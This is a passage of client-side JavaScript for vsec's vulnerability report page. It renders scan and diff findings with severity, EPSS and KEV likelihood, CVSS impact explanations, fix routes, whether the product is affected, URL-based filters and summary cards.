(function () {
  "use strict";

  // Everything from DATA is put on the page as text: package names and paths
  // come from scanned images and files.
  const D = DATA;
  // A comparison of two scans (vsec diff): its rows are B's open
  // vulnerabilities and those A had and B fixed, each with its change.
  const DIFF = D.diff || null;
  const CHANGES = [["all", "All"], ["fixed", "Fixed in B"], ["new", "New in B"], ["open", "Still open"]];
  const CHANGE_LABEL = { fixed: "fixed", new: "new", open: "still open" };
  const CHANGE_HINT = {
    fixed: "Open in A, not open in B: B upgraded, dropped or stopped shipping the package",
    new: "Open in B, not open in A",
    open: "Open in both, whatever the package's version",
  };
  const CHANGE_RANK = { open: 0, fixed: 1, new: 2 };
  const SEV = ["critical", "high", "medium", "low", "negligible", "unknown"];
  const SEV_RANK = { critical: 5, high: 4, medium: 3, low: 2, negligible: 1, unknown: 0 };
  const SEV_LABEL = { critical: "Critical", high: "High", medium: "Medium", low: "Low", negligible: "Negligible", unknown: "Unknown" };
  const SEV_VAR = { critical: "--critical", high: "--high", medium: "--medium", low: "--low", negligible: "--unknown", unknown: "--unknown" };
  // How likely exploitation is: known exploited or EPSS at the policy's
  // threshold, at least 1%, below that, or not scored at all. An EPSS
  // threshold of 0 turns EPSS off, so only a KEV listing counts as likely.
  const PROB = ["likely", "possible", "unlikely", "unscored"];
  const EPSS_OFF = !(D.policy && D.policy.epss > 0);
  const LIKELY = EPSS_OFF ? Infinity : D.policy.epss;
  const POSSIBLE = LIKELY > 0.01 ? 0.01 : LIKELY / 10;
  // Rows of the risk map: severities, with the lowest ones together.
  const SEV_GROUPS = [["critical", ["critical"]], ["high", ["high"]], ["medium", ["medium"]], ["lower", ["low", "negligible", "unknown"]]];
  // Fixable and No fix yet split Open: a fix the product can take, or none yet.
  const STATES = [["fixable", "Fixable"], ["no-fix", "No fix yet"], ["open", "All open"], ["not-shipped", "Not shipped"], ["not-used", "Not used"], ["not-affected", "Not affected"], ["all", "All"]];
  // The diff page has no statuses, so there the two are fix filters.
  const FIXES = [["", "Any fix"], ...(DIFF ? [["fixable", "Fixable"], ["no-fix", "No fix yet"]] : []), ["rebuild", "Rebuild with updates"], ["patch", "Patch upgrade"],
    ["minor", "Minor upgrade"], ["major", "Major upgrade"], ["upgrade", "Upgrade"]];
  const ROUTE_LABEL = { rebuild: "rebuild", patch: "patch", minor: "minor", major: "major", upgrade: "upgrade" };
  const ROUTE_HINT = {
    rebuild: "A distribution package: rebuilding the image with today's updates fixes it",
    patch: "A patch release of the same minor version fixes it",
    minor: "A newer minor version fixes it",
    major: "Only a newer major version fixes it; callers may need changes",
    upgrade: "A newer version fixes it",
  };
  const KEV_URL = "https://www.cisa.gov/known-exploited-vulnerabilities-catalog";
  const REACH = { called: "vulnerable code called", present: "vulnerable code linked", "not-present": "vulnerable code not used" };
  // How strongly the product is affected, strongest first: the Affected
  // column, its chips and its sort. The row's data names one of these.
  const AFF = ["called", "linked", "unknown", "unused", "not-shipped", "not-used", "rejected"];
  const AFF_LABEL = { called: "Confirmed", linked: "Likely", unknown: "Unknown", unused: "Not affected", "not-shipped": "Not shipped", "not-used": "Not used", rejected: "Not affected" };
  const AFF_NOTE = { called: "code called", linked: "code in the binary", unknown: "code not checked", unused: "code not used", "not-shipped": "tests or development", "not-used": "on disk, nothing uses it", rejected: "CVE rejected" };
  const AFF_CHIP = { called: "Confirmed", linked: "Likely", unknown: "Unknown", unused: "Code not used", "not-shipped": "Not shipped", "not-used": "Not used", rejected: "CVE rejected" };
  const AFF_HINT = {
    called: "govulncheck traced a call from the product's Go code to the vulnerable function: the product uses it.",
    linked: "The Go binary contains the vulnerable function. The Go linker leaves out code that nothing can reach, so it is probably used, but govulncheck cannot tell from a binary whether it is called. A scan of the source can confirm it.",
    unknown: "Nothing checked whether the product uses the vulnerable code; only the installed version is in the advisory's vulnerable range. vsec checks code only for Go, with govulncheck, and only for advisories in the Go vulnerability database: Python and npm advisories do not name the vulnerable function. Treat it as affected until someone checks.",
    unused: "govulncheck found that the product does not use the vulnerable code: the binary does not contain the function, or the source never calls it.",
    "not-shipped": "Used only for tests, development or the build: a development dependency, a Go module only tests use, or a file listed in not_shipped in .vsec.toml. The product does not contain it.",
    "not-used": "On this host but not used: a kernel that is installed but does not run, or a directory nothing loads, such as one an RPM upgrade moved aside or the packages of a Python version the host no longer has.",
    rejected: "Whoever assigned the CVE withdrew it, for example as a duplicate or as no vulnerability.",
  };
  const AFF_VAR = { called: "--critical", linked: "--high", unknown: "--muted", unused: "--faint", "not-shipped": "--faint", "not-used": "--faint", rejected: "--faint" };

  // The kinds of scan a finding comes from: the Found in column and its chips.
  const KINDS = ["repo", "image", "file", "host"];
  const KIND_CHIP = { repo: "Repo", image: "Images", file: "Files", host: "Host" };
  const KIND_HINT = {
    repo: "Found in the repository's lockfiles and go.mod files: what the code requires at the scanned commit. A package only here may never reach an image.",
    image: "Found in a container image, including the distribution's packages, which no lockfile lists.",
    file: "Found in a single file or SBOM given to the scan.",
    host: "Found on the running system: its RPMs, and the binaries and packages installed outside them.",
  };

  // Who can attack, from the CVSS vector, in plain words for a hover.
  const ACCESS_HINT = {
    "remote, unauthenticated": "Anyone who can send data to the vulnerable code over a network can attack: no account or login, and nobody else has to do anything (CVSS attack vector network, no privileges, no user interaction).",
    "remote, needs login": "The attacker comes over the network but needs an account first (CVSS privileges required).",
    "remote, needs user action": "The attacker comes over the network, but a user must do something first, such as open a file or a link (CVSS user interaction required).",
    "adjacent network": "The attacker must be on the same local network, such as the same Wi-Fi, VLAN or Bluetooth range (CVSS attack vector adjacent).",
    local: "The attacker must already run code or have a shell on the machine, or get a user there to open a file (CVSS attack vector local).",
    physical: "The attacker must touch the device (CVSS attack vector physical).",
  };
  const CONDITION_HINT = {
    "needs login": "The attacker needs an account (CVSS privileges required).",
    "needs user action": "A user must do something, such as open a file or a link (CVSS user interaction required).",
    "hard to exploit": "The attack depends on conditions the attacker does not control, such as winning a race or knowing a secret (CVSS attack complexity high, or attack requirements present).",
    "reaches beyond the vulnerable component": "A successful attack affects other components too, such as a browser that runs injected script, or an escape from a sandbox (CVSS scope changed).",
  };
  const GENERAL = "This describes the vulnerability wherever it occurs, not this product: the Affected column says whether the product uses the vulnerable code.";
  // accessHint explains who can attack and what else the attack needs.
  function accessHint(x) {
    return [x.access + ": " + (ACCESS_HINT[x.access] || ""), ...(x.conditions || []).map((c) => c + ": " + (CONDITION_HINT[c] || "")), GENERAL].join("\n");
  }

  // Package databases, which say nothing about where a package is used.
  const DB_PATH = /^\/(var\/lib\/(dpkg|rpm|apk)|usr\/lib\/sysimage\/rpm|usr\/share\/doc|lib\/apk\/db)\//;
  const DATA_LABEL = { advisory: "advisory", nvd: "NVD (less precise)", fedora: "Fedora updates" };
  const EXPOSURE_LABEL = { internet: "internet", internal: "internal" };
  const hasDeadlines = !!(D.policy && D.policy.deadlines && Object.keys(D.policy.deadlines).length);

  function el(tag, props, ...kids) {
    const e = document.createElement(tag);
    if (props) {
      for (const [k, v] of Object.entries(props)) {
        if (v === null || v === undefined || v === false) continue;
        if (k === "class") e.className = v;
        else if (k === "text") e.textContent = v;
        else if (k === "sev") {
          e.style.setProperty("--c", "var(" + SEV_VAR[v] + ")");
          e.style.setProperty("--ink", "var(" + SEV_VAR[v] + "-ink, var(" + SEV_VAR[v] + "))");
        }
        else if (k.startsWith("on")) e.addEventListener(k.slice(2), v);
        else e.setAttribute(k, v === true ? "" : v);
      }
    }
    for (const k of kids.flat()) {
      if (k === null || k === undefined || k === false) continue;
      e.append(k instanceof Node ? k : String(k));
    }
    return e;
  }
  const $ = (id) => document.getElementById(id);
  const fmt = (n) => n.toLocaleString("en-US");
  const plural = (n, one, many) => fmt(n) + " " + (n === 1 ? one : many);
  const sevColor = (s) => "var(" + SEV_VAR[s] + ")";
  // percent rounds down, as findings.Percent does: 9.99% is 9.9%, never the
  // next band's 10%.
  function percent(p) {
    const v = 100 * p + 1e-9; // 0.29 is 28.999… in floating point
    if (v >= 10) return Math.floor(v) + "%";
    if (v >= 1) return (Math.floor(10 * v) / 10).toFixed(1).replace(/\.0$/, "") + "%";
    if (v < 0.01) return "<0.01%";
    return (Math.floor(100 * v) / 100).toFixed(2) + "%";
  }
  function ordinal(n) {
    const s = ["th", "st", "nd", "rd"], v = n % 100;
    return n + (s[(v - 20) % 10] || s[v] || s[0]);
  }
  const percentile = (p) => ordinal(Math.floor(100 * p)) + " percentile";
  const PROB_LABEL = EPSS_OFF
    ? { likely: "KEV", possible: "≥ " + percent(POSSIBLE), unlikely: "< " + percent(POSSIBLE), unscored: "not scored" }
    : { likely: "KEV or ≥ " + percent(LIKELY), possible: percent(POSSIBLE) + "–" + percent(LIKELY), unlikely: "< " + percent(POSSIBLE), unscored: "not scored" };
  const PROB_HINT = {
    likely: EPSS_OFF ? "Known exploited: in CISA's KEV catalog" : "Known exploited (CISA KEV), or EPSS at least " + percent(LIKELY) + ": likely to be exploited in the next 30 days",
    possible: EPSS_OFF ? "EPSS at least " + percent(POSSIBLE) : "EPSS between " + percent(POSSIBLE) + " and " + percent(LIKELY),
    unlikely: "EPSS below " + percent(POSSIBLE),
    unscored: "No EPSS score: the vulnerability has no CVE id, or FIRST has not scored it yet",
  };
  const PROB_VAR = { likely: "--critical", possible: "--high", unlikely: "--unknown", unscored: "--unknown" };
  function bucket(r) {
    if (r.kev || (r.epss || 0) >= LIKELY) return "likely";
    if ((r.epss || 0) >= POSSIBLE) return "possible";
    return r.epss ? "unlikely" : "unscored";
  }
  // probRank orders by probability: known exploited first, unscored last.
  const probRank = (r) => (r.kev ? 2 : 0) + (r.epss || -1);
  // riskVar colours a cell of the risk map: severity and probability together.
  function riskVar(sevGroup, prob) {
    if (prob === "unscored") return "--unknown";
    const risk = { critical: 3, high: 2, medium: 1, lower: 0 }[sevGroup] + { likely: 2, possible: 1, unlikely: 0 }[prob];
    return risk >= 4 ? "--critical" : risk >= 3 ? "--high" : risk >= 2 ? "--medium" : "--low";
  }
  const sevGroupOf = (sev) => SEV_GROUPS.find(([, list]) => list.includes(sev))[0];

  function link(id, cls) {
    const url = D.urls[id];
    if (!url) return el("span", { class: cls, text: id });
    return el("a", { class: cls, href: url, target: "_blank", rel: "noopener noreferrer", text: id, onclick: (e) => e.stopPropagation() });
  }
  function extLink(url, text) {
    return el("a", { href: url, target: "_blank", rel: "noopener noreferrer", text: text, onclick: (e) => e.stopPropagation() });
  }
  // linked writes a sentence about Fedora's data with its updates and bugs as
  // links: "Fedora bug 2598151 is open".
  function linked(text) {
    return text.split(/(FEDORA-\d{4}-[0-9a-f]{10}|(?<=Fedora bugs? (?:\d+, )*)\d{6,})/).filter(Boolean).map((part) =>
      /^FEDORA-/.test(part) ? extLink("https://bodhi.fedoraproject.org/updates/" + part, part)
        : /^\d{6,}$/.test(part) ? extLink("https://bugzilla.redhat.com/show_bug.cgi?id=" + part, part) : part);
  }
  // siteOf names who runs the page at url, for a link to it.
  const SITES = { "nvd.nist.gov": "NVD", "access.redhat.com": "Red Hat", "github.com": "GitHub", "pkg.go.dev": "the Go vulnerability database", "osv.dev": "OSV" };
  function siteOf(url) {
    const host = new URL(url).hostname;
    return SITES[host] || host;
  }
  // breakable lets a path or a module name wrap only after a slash, as
  // "github.com/andybalholm/ brotli", never inside a name.
  function breakable(s) {
    return s.split("/").flatMap((part, i, all) => (i < all.length - 1 ? [part + "/", document.createElement("wbr")] : [part]));
  }
  // versionBreaks lets a long distribution version wrap after a "+", "~" or
  // ":", as in 0.5.11+git20210903+057cd650a4ed-3build1.
  function versionBreaks(v) {
    return v.split(/(?<=[+~:])/).flatMap((part, i) => (i ? [document.createElement("wbr"), part] : [part]));
  }
  function pill(sev) {
    return el("span", { class: "sev-pill", sev: sev, text: SEV_LABEL[sev] });
  }
  function dueText(r) {
    if (!r.due) return "";
    if (r.overdue) return "overdue by " + plural(-r.due_days, "day", "days");
    if (r.due_days === 0) return "due today";
    return "due in " + plural(r.due_days, "day", "days");
  }
  function daysAgo(date) {
    const days = Math.floor((Date.parse(D.generated.slice(0, 10)) - Date.parse(date)) / 86400000);
    if (!(days >= 0)) return "";
    return days === 0 ? "today" : plural(days, "day", "days") + " ago";
  }

  // impactText names what an attack could do from the CVSS impact levels, as a
  // security reader says it: "denial of service", "disclosure, tampering".
  function impactText(cia) {
    if (!cia) return "";
    const [c, i, a] = cia;
    if (c === "high" && i === "high" && a === "high") return "full compromise";
    const parts = [];
    if (c !== "none") parts.push((c === "low" ? "partial " : "") + "disclosure");
    if (i !== "none") parts.push((i === "low" ? "partial " : "") + "tampering");
    if (a !== "none") parts.push(a === "low" ? "degraded service" : "denial of service");
    return parts.length ? parts.join(", ") : "no direct impact";
  }
  // Who scored a CVSS vector, by the source the data names. NVD names the
  // CVE Numbering Authority that published a CVE, often the project itself,
  // only by a UUID.
  const CVSS_FROM = { "nvd@nist.gov": "NVD", "security-advisories@github.com": "GitHub", "cve@mitre.org": "MITRE", "secalert@redhat.com": "Red Hat" };
  function cvssFrom(src) {
    if (!src) return "";
    if (/^[0-9a-f]{8}-[0-9a-f]{4}-/.test(src)) return "CNA";
    return CVSS_FROM[src] || src;
  }
  // scoreBand is the severity CVSS gives a base score.
  const scoreBand = (s) => (s >= 9 ? "critical" : s >= 7 ? "high" : s >= 4 ? "medium" : s > 0 ? "low" : "none");
  // scoreDisagrees: the CVSS score falls in another band than the severity,
  // as when Debian rates negligible what NVD scores 9.8.
  const scoreDisagrees = (r) => !!r.details.cvss_score && r.severity !== "unknown" && scoreBand(r.details.cvss_score) !== r.severity;

  // impactHint explains impactText's words for a hover.
  function impactHint(cia) {
    const [c, i, a] = cia;
    const out = [];
    if (c === "high" && i === "high" && a === "high") out.push("Full compromise: an attacker can read and change everything the vulnerable component handles, and stop it. Often this means running their own code.");
    else {
      if (c !== "none") out.push(c === "high" ? "Disclosure: an attacker can read all data the component handles, such as files, memory or secrets." : "Partial disclosure: an attacker can read some data, but cannot choose all of it.");
      if (i !== "none") out.push(i === "high" ? "Tampering: an attacker can change any data the component handles." : "Partial tampering: an attacker can change some data, but cannot control all of it.");
      if (a !== "none") out.push(a === "high" ? "Denial of service: an attacker can stop the component, for example crash it or exhaust its memory." : "Degraded service: an attacker can slow the component down or disrupt it in part.");
      if (!out.length) out.push("No direct impact on the vulnerable component's own data or service.");
    }
    out.push("CVSS: " + levelsText(cia) + ".", GENERAL);
    return out.join("\n");
  }

  // levelsText spells out the CVSS impact metrics behind impactText.
  function levelsText(cia) {
    return "confidentiality " + cia[0] + ", integrity " + cia[1] + ", availability " + cia[2];
  }
  // impactRank sorts by what an attack could do, then by who can attack.
  function impactRank(r) {
    const x = r.details || {};
    if (!x.cia) return -1;
    const level = { high: 2, low: 1, none: 0 };
    return 10 * x.cia.reduce((n, l) => n + level[l], 0) + (x.access === "remote, unauthenticated" ? 2 : (x.access || "").startsWith("remote") ? 1 : 0);
  }
  // summary is the first sentence of a description, for a table row.
  function summary(text) {
    if (!text) return "";
    const m = /^(.+?[.!?])(\s|$)/s.exec(text);
    return (m ? m[1] : text).replace(/\s+/g, " ").trim();
  }

  // Rows with what filtering and sorting need.
  const rows = D.rows.map((r, i) => Object.assign({}, r, {
    index: i,
    rank: SEV_RANK[r.severity] ?? 0,
    prob: bucket(r),
    title: summary(r.details.description),
    irank: impactRank(r),
    affected: r.affected || "unknown",
    text: [r.package, ...(r.packages || []), r.version, r.ecosystem, r.status, r.advisory || "",
      r.details.description || "", impactText(r.details.cia), r.details.access || "", AFF_LABEL[r.affected || "unknown"], AFF_NOTE[r.affected || "unknown"],
      ...(r.details.cwes || []), ...r.ids, ...r.found.flatMap((f) => f.where), ...r.locations,
      r.change ? CHANGE_LABEL[r.change] : "", r.versions || "", r.note || ""].join("\n").toLowerCase(),
  }));
  const ecosystems = [...new Set(rows.map((r) => r.ecosystem))].sort();
  const locations = D.locations;
  // A location's short name, without its kind: "proxy".
  const placeLabel = Object.fromEntries(locations.map((l) => [l.name, l.label]));
  // The locations with the counts the Where table and the location filter
  // show: those of the summary on a scan's page.
  let placed = locations;
  // A location named with its kind: "image proxy", "repository files".
  const locationLabel = Object.fromEntries(locations.map((l) => [l.name, l.kind === "repo" ? l.label : l.kind + " " + l.label]));
  const kinds = KINDS.filter((k) => rows.some((r) => r.kinds.includes(k)));

  // A scan opens on what the product can fix now, the number to keep at 0.
  const defaults = () => ({ q: "", state: DIFF ? "open" : "fixable", prob: new Set(PROB), sev: new Set(SEV), aff: new Set(AFF), kind: new Set(KINDS), eco: new Set(ecosystems), kev: false, overdue: false,
    fix: "", loc: "", change: "all", sort: DIFF ? "change" : "epss", dir: -1 });
  let state = defaults();
  const expanded = new Set();

  // The filters live in the URL's fragment, so a reload or a shared link keeps them.
  function saveHash() {
    const p = new URLSearchParams();
    const d = defaults();
    if (state.q) p.set("q", state.q);
    if (state.state !== d.state) p.set("state", state.state);
    if (state.prob.size !== PROB.length) p.set("prob", [...state.prob].join(","));
    if (state.sev.size !== SEV.length) p.set("sev", [...state.sev].join(","));
    if (state.aff.size !== AFF.length) p.set("aff", [...state.aff].join(","));
    if (state.kind.size !== KINDS.length) p.set("in", [...state.kind].join(","));
    if (state.eco.size !== ecosystems.length) p.set("eco", [...state.eco].join(","));
    if (state.kev) p.set("kev", "1");
    if (state.overdue) p.set("due", "1");
    if (state.fix) p.set("fix", state.fix);
    if (state.loc) p.set("loc", state.loc);
    if (state.change !== d.change) p.set("change", state.change);
    if (state.sort !== d.sort || state.dir !== d.dir) p.set("sort", (state.dir < 0 ? "-" : "") + state.sort);
    const s = p.toString();
    history.replaceState(null, "", s ? "#" + s : location.pathname + location.search);
  }
  function loadHash() {
    const p = new URLSearchParams(location.hash.slice(1));
    const s = defaults();
    if (p.has("q")) s.q = p.get("q");
    if (!DIFF && STATES.some(([k]) => k === p.get("state"))) s.state = p.get("state");
    if (p.has("prob")) s.prob = new Set(p.get("prob").split(",").filter((x) => PROB.includes(x)));
    if (p.has("sev")) s.sev = new Set(p.get("sev").split(",").filter((x) => SEV.includes(x)));
    if (p.has("aff")) s.aff = new Set(p.get("aff").split(",").filter((x) => AFF.includes(x)));
    if (p.has("in")) s.kind = new Set(p.get("in").split(",").filter((x) => KINDS.includes(x)));
    if (p.has("eco")) s.eco = new Set(p.get("eco").split(",").filter((x) => ecosystems.includes(x)));
    s.kev = p.get("kev") === "1";
    s.overdue = p.get("due") === "1" && hasDeadlines;
    if (p.has("fix")) {
      // Links from before these had names.
      const v = { 1: "fixable", released: "fixable", none: "no-fix" }[p.get("fix")] || p.get("fix");
      if (FIXES.some(([k]) => k === v)) s.fix = v;
      else if (STATES.some(([k]) => k === v)) s.state = v;
    }
    if (p.has("loc") && locationLabel[p.get("loc")] !== undefined) s.loc = p.get("loc");
    if (DIFF && CHANGES.some(([k]) => k === p.get("change"))) s.change = p.get("change");
    if (p.has("sort")) {
      const v = p.get("sort");
      s.dir = v.startsWith("-") ? -1 : 1;
      s.sort = v.replace(/^-/, "");
    }
    state = s;
  }

  function fixPasses(r, fix) {
    return !fix || (fix === "fixable" || fix === "no-fix" ? stateIs(r, fix) : r.fix_route === fix);
  }

  // stateIs reports whether r shows under status s.
  function stateIs(r, s) {
    switch (s) {
      case "all": return true;
      case "fixable": return r.state === "open" && Boolean(r.fixable);
      case "no-fix": return r.state === "open" && !r.fixable;
      default: return r.state === s;
    }
  }

  // passes reports whether r shows under the filters, leaving one out: the
  // chips of that filter count the rows each of its choices would show.
  function passes(r, skip) {
    if (skip !== "change" && DIFF && state.change !== "all" && r.change !== state.change) return false;
    if (skip !== "state" && !stateIs(r, state.state)) return false;
    if (skip !== "prob" && !state.prob.has(r.prob)) return false;
    if (skip !== "sev" && !state.sev.has(r.severity)) return false;
    if (skip !== "aff" && !state.aff.has(r.affected)) return false;
    if (skip !== "kind" && !r.kinds.some((k) => state.kind.has(k))) return false;
    if (skip !== "eco" && !state.eco.has(r.ecosystem)) return false;
    if (skip !== "kev" && state.kev && !r.kev) return false;
    if (skip !== "overdue" && state.overdue && !r.overdue) return false;
    if (skip !== "fix" && !fixPasses(r, state.fix)) return false;
    if (skip !== "loc" && state.loc && !r.locations.includes(state.loc)) return false;
    if (skip !== "q" && state.q && !queryPasses(r, state.q)) return false;
    return true;
  }

  // queryPasses reports whether r has every word of the search box at the
  // start of a word, so that "ws" finds the ws package and not "allows".
  // "package:NAME" matches the package name exactly, as a click on a row's
  // package sets it.
  function queryPasses(r, q) {
    for (const word of q.toLowerCase().split(/\s+/)) {
      if (!word) continue;
      const pkg = /^package:(.+)$/.exec(word);
      if (pkg) {
        if (r.package.toLowerCase() !== pkg[1] && !(r.packages || []).some((p) => p.toLowerCase() === pkg[1])) return false;
      } else if (!new RegExp("(^|[^a-z0-9])" + word.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).test(r.text)) {
        return false;
      }
    }
    return true;
  }

  function compare(a, b) {
    let c = 0;
    switch (state.sort) {
      case "package": c = a.package.localeCompare(b.package) || a.version.localeCompare(b.version); break;
      case "id": c = a.id.localeCompare(b.id, undefined, { numeric: true }); break;
      case "status": c = a.status.localeCompare(b.status); break;
      case "found": c = foundCount(a) - foundCount(b); break;
      case "epss": c = probRank(a) - probRank(b) || a.rank - b.rank; break;
      case "impact": c = a.irank - b.irank || a.rank - b.rank; break;
      case "affected": c = AFF.indexOf(b.affected) - AFF.indexOf(a.affected) || probRank(a) - probRank(b); break;
      case "change": c = CHANGE_RANK[a.change] - CHANGE_RANK[b.change] || probRank(a) - probRank(b); break;
      case "severity": c = a.rank - b.rank || (a.state === "open") - (b.state === "open") || a.kev - b.kev; break;
      default: c = probRank(a) - probRank(b) || a.rank - b.rank;
    }
    c *= state.dir;
    return c || probRank(b) - probRank(a) || b.rank - a.rank || a.package.localeCompare(b.package) || a.id.localeCompare(b.id);
  }

  function changed(fn) {
    return (...args) => {
      fn(...args);
      saveHash();
      render();
    };
  }

  // The summary cards, with whether each is pressed: a card filters the table.
  const cards = [];

  function bar(counts, keys, total, colorOf) {
    const b = el("div", { class: "bar" });
    for (const k of keys) {
      const n = counts[k] || 0;
      if (!n) continue;
      const seg = el("span", { title: fmt(n) });
      seg.style.width = (100 * n / total) + "%";
      seg.style.background = colorOf(k);
      b.append(seg);
    }
    return b;
  }

  // Header, summary and the panels. A scan's summary changes with the
  // Ecosystem filter later: see renderScanSummary.
  function renderStatic() {
    $("title").textContent = DIFF ? "Diff" : D.title;
    $("details").replaceChildren(...(D.details || []).map((d) => el("span", { text: d })));
    if (D.notes && D.notes.length) {
      $("notes").hidden = false;
      $("notes").replaceChildren(...D.notes.map((n) => el("li", { text: n })));
    }
    if (DIFF) {
      renderDiffStatic();
    } else {
      renderScanSummary();
    }
    renderGuide();

    renderScanned();
    setupPackages();

    $("footer").textContent = "Generated " + D.generated + (D.version ? " by vsec " + D.version : "") +
      ".";
  }

  // renderDiffStatic names the two sides and counts what B fixed, added and
  // still has, in cards that filter the table.
  function renderDiffStatic() {
    const side = (name, s) => el("div", { class: "side" }, el("b", { class: "side-name", text: name }), el("span", { class: "side-title", text: s.title }),
      ...(s.details || []).map((d) => el("span", { class: "side-detail", text: d })));
    $("details").replaceChildren(side("A", DIFF.a), side("B", DIFF.b), el("div", { class: "side both", text: "Both " + DIFF.matched }));
    const card = (kind, value, cls) => {
      const mine = rows.filter((r) => r.change === kind);
      const counts = {};
      for (const r of mine) counts[r.severity] = (counts[r.severity] || 0) + 1;
      const b = el("button", { class: "card diff-card " + (value ? cls : "zero"), title: CHANGE_HINT[kind], onclick: changed(() => { state.change = state.change === kind ? "all" : kind; }) },
        el("span", { class: "label", text: CHANGES.find(([k]) => k === kind)[1] }), el("span", { class: "value", text: fmt(value) }),
        el("span", { class: "hint", text: CHANGE_HINT[kind] }), value ? bar(counts, SEV, value, sevColor) : null);
      cards.push([b, () => state.change === kind]);
      return b;
    };
    $("summary").classList.add("diff-cards");
    $("summary").replaceChildren(card("fixed", DIFF.fixed, "good"), card("new", DIFF.new, "new"), card("open", DIFF.open, ""));
  }

  // countsOf counts rs as the summary cards show them, the open rows by
  // severity and the others by why, as report.Count does.
  function countsOf(rs) {
    const c = { open: 0, by_severity: {}, kev: 0, fixable: 0, overdue: 0, not_shipped: 0, not_used: 0, not_present: 0, rejected: 0, locations: 0 };
    const places = new Set();
    for (const r of rs) {
      switch (r.state) {
        case "open":
          c.open++;
          c.by_severity[r.severity] = (c.by_severity[r.severity] || 0) + 1;
          if (r.kev) c.kev++;
          if (r.fixable) c.fixable++;
          if (r.overdue) c.overdue++;
          for (const l of r.locations) places.add(l);
          break;
        case "not-shipped": c.not_shipped++; break;
        case "not-used": c.not_used++; break;
        default: if (r.affected === "rejected") c.rejected++; else c.not_present++;
      }
    }
    c.locations = places.size;
    return c;
  }

  // locationsOf counts the open rows of rs in each location, the most severe
  // first, as the Where table shows them; equal ones keep the data's order.
  function locationsOf(rs) {
    const by = new Map(locations.map((l) => [l.name, Object.assign({}, l, { open: 0, fixable: 0, by_severity: {}, kev: 0 })]));
    for (const r of rs) {
      if (r.state !== "open") continue;
      for (const name of r.locations) {
        const l = by.get(name);
        if (!l) continue;
        l.open++;
        if (r.fixable) l.fixable++;
        l.by_severity[r.severity] = (l.by_severity[r.severity] || 0) + 1;
        if (r.kev) l.kev++;
      }
    }
    const rank = (l) => [l.kev, l.by_severity.critical || 0, l.by_severity.high || 0, l.by_severity.medium || 0, l.open];
    return [...by.values()].sort((a, b) => {
      const x = rank(a), y = rank(b);
      const i = x.findIndex((n, k) => n !== y[k]);
      return i < 0 ? 0 : y[i] - x[i];
    });
  }

  // The ecosystems the summary counts: those the Ecosystem filter shows, as
  // --ecosystem opens the page with only some.
  const ecoKey = () => [...state.eco].sort().join(",");
  let summaryFor = null;

  // renderScanSummary shows the summary cards, the risk map and the Where
  // table of a scan. They count the rows of the ecosystems the filter shows,
  // so each number matches the rows a click on it shows.
  function renderScanSummary() {
    summaryFor = ecoKey();
    cards.length = 0;
    const shown = rows.filter((r) => state.eco.has(r.ecosystem));
    const c = countsOf(shown);
    placed = locationsOf(shown);
    // A card per status, with its rows by severity; a click shows them.
    const card = (label, value, hint, cls, status, mine) => {
      const by = {};
      for (const r of mine) by[r.severity] = (by[r.severity] || 0) + 1;
      const legend = el("div", { class: "legend" });
      for (const s of SEV) {
        if (!by[s]) continue;
        const dot = el("span", { class: "dot" });
        dot.style.background = sevColor(s);
        legend.append(el("span", null, dot, SEV_LABEL[s], el("b", { text: fmt(by[s]) })));
      }
      const b = el("button", { class: "card " + (value ? cls : "zero"), title: hint, onclick: changed(() => { state.state = state.state === status ? defaults().state : status; }) },
        el("span", { class: "label", text: label }), el("span", { class: "value", text: fmt(value) }), el("span", { class: "hint", text: hint }),
        value ? bar(by, SEV, value, sevColor) : null, value ? legend : null);
      cards.push([b, () => state.state === status]);
      return b;
    };
    const fixable = shown.filter((r) => stateIs(r, "fixable")), noFix = shown.filter((r) => stateIs(r, "no-fix"));
    const exploited = (rs) => { const n = rs.filter((r) => r.kev).length; return n ? fmt(n) + " known exploited" : ""; };
    const packages = new Set(noFix.map((r) => r.nofix)).size;
    const spots = new Set(fixable.flatMap((r) => r.locations)).size;
    const where = D.unit && spots ? "in " + plural(spots, D.unit.replace(/s$/, ""), D.unit) : "";
    const hint = (...parts) => parts.filter(Boolean).join(" · ");
    const list = [
      card("Fixable", fixable.length, fixable.length ? hint(exploited(fixable), where, "Goal: 0") : "Nothing to fix now. Goal: 0", "main" + (fixable.length ? "" : " good"), "fixable", fixable),
      card("No fix yet", noFix.length, noFix.length ? hint("in " + plural(packages, "package", "packages") + ", waiting for a fix", exploited(noFix)) : "every open vulnerability has a fix", "", "no-fix", noFix)];
    if (hasDeadlines) {
      const b = el("button", { class: "card " + (c.overdue ? "overdue" : "zero"), title: "Open past the deadline for their severity", onclick: changed(() => { state.overdue = !state.overdue; if (state.overdue) state.state = "open"; }) },
        el("span", { class: "label", text: "Overdue" }), el("span", { class: "value", text: fmt(c.overdue) }), el("span", { class: "hint", text: "open past the deadline for their severity" }));
      cards.push([b, () => state.overdue]);
      list.push(b);
    }
    list.push(card("Not affected", c.not_present + (c.rejected || 0), notAffectedHint(c), "", "not-affected", shown.filter((r) => r.state === "not-affected")));
    $("summary").style.setProperty("--n", list.length - 1);
    $("summary").replaceChildren(...list);
    renderNoFix(shown);

    if (placed.length > 1) {
      $("locations-panel").hidden = false;
      const worst = placed[0];
      $("locations-hint").textContent = plural(placed.length, "location", "locations") + (worst.open ? " · most severe first: " + worst.label : "");
      const head = el("thead", null, el("tr", null, el("th", { text: "Location" }), el("th", { text: "Exposure" }), el("th", { class: "num", text: "Fixable" }), el("th", { class: "num", text: "Open" }), el("th", { text: "" }),
        ...["critical", "high", "medium", "low"].map((s) => el("th", { class: "num", text: SEV_LABEL[s] })), el("th", { class: "num", text: "KEV" })));
      const body = el("tbody");
      for (const l of placed) {
        const lb = el("div", { class: "loc-bar" });
        for (const s of SEV) {
          const n = l.by_severity[s] || 0;
          if (!n) continue;
          const seg = el("span", { title: SEV_LABEL[s] + ": " + fmt(n) });
          seg.style.width = (100 * n / l.open) + "%";
          seg.style.background = sevColor(s);
          lb.append(seg);
        }
        const num = (n) => el("td", { class: "num" + (n ? "" : " zero"), text: n ? fmt(n) : "–" });
        body.append(el("tr", { class: "pick", title: "Show the findings in " + locationLabel[l.name], onclick: changed(() => { state.loc = l.name; $("findings").scrollIntoView({ behavior: "smooth" }); }) },
          el("td", { text: locationLabel[l.name] }), el("td", { class: l.exposure ? "exposure-" + l.exposure : "muted", text: EXPOSURE_LABEL[l.exposure] || "not set" }), num(l.fixable), num(l.open), el("td", { class: "loc-bar-cell" }, lb),
